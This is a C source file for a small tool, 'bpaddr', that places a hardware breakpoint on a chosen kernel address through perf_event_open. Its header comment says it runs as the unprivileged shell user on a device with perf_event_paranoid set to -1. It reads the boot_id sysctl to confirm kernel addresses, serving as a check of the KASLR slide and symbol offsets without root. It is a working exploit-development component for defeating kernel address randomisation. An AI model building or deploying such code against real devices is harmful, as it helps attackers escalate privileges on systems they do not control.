// Validate a computed kernel address with a hardware breakpoint.
//
//   perf_event_paranoid == -1 on this device, so PERF_TYPE_BREAKPOINT accepts
//   kernel addresses even for uid 2000.  Setting a *read* watchpoint on
//   sysctl_bootid and then reading /proc/sys/kernel/random/boot_id makes the
//   event count fire iff the address is really the sysctl's data buffer -- an
//   independent check of the KASLR slide and of our symbol offsets, without any
//   root, ftrace or /proc/kallsyms access.
//
// usage: bpaddr <hex-addr> [r|w|x] [nrounds]
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/hw_breakpoint.h>
#include <linux/perf_event.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/syscall.h>
#include <unistd.h>

static int open_bp(uint64_t addr, int bp_type, uint64_t len)
{
    struct perf_event_attr a;
    memset(&a, 0, sizeof(a));
    a.type = PERF_TYPE_BREAKPOINT;
    a.size = sizeof(a);
    a.bp_type = bp_type;
    a.bp_addr = addr;
    a.bp_len = len;
    a.disabled = 1;
    a.exclude_hv = 1;
    return (int)syscall(SYS_perf_event_open, &a, 0, -1, -1, 0);
}

int main(int argc, char **argv)
{
    uint64_t addr;
    int bp_type = HW_BREAKPOINT_R;
    int rounds = 200;
    uint64_t cnt = 0;

    if (argc < 2) {
        fprintf(stderr, "usage: %s <hexaddr> [r|w|x] [rounds]\n", argv[0]);
        return 2;
    }
    addr = strtoull(argv[1], NULL, 0);
    if (argc > 2) {
        if (argv[2][0] == 'w') bp_type = HW_BREAKPOINT_W;
        else if (argv[2][0] == 'x') bp_type = HW_BREAKPOINT_X;
    }
    if (argc > 3)
        rounds = atoi(argv[3]);

    uint64_t len = (argc > 4) ? strtoull(argv[4], NULL, 0) : 8;
    int fd = open_bp(addr, bp_type, len);
    if (fd < 0) {
        printf("perf_event_open: %d (%s)\n", errno, strerror(errno));
        return 1;
    }
    ioctl(fd, PERF_EVENT_IOC_RESET, 0);
    ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);

    if (bp_type == HW_BREAKPOINT_X) {
        for (int i = 0; i < rounds; i++)
            (void)!getpid();
    } else {
        for (int i = 0; i < rounds; i++) {
            char b[128];
            int f = open("/proc/sys/kernel/random/boot_id", O_RDONLY);
            if (f >= 0) {
                (void)!read(f, b, sizeof(b));
                close(f);
            }
        }
    }
    ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
    if (read(fd, &cnt, sizeof(cnt)) != sizeof(cnt))
        cnt = 0;
    close(fd);

    printf("addr=%#llx type=%d len=%llu -> count=%llu (%s)\n",
           (unsigned long long)addr, bp_type, (unsigned long long)len,
           (unsigned long long)cnt, cnt ? "ADDRESS CONFIRMED" : "no hits");
    return cnt ? 0 : 1;
}
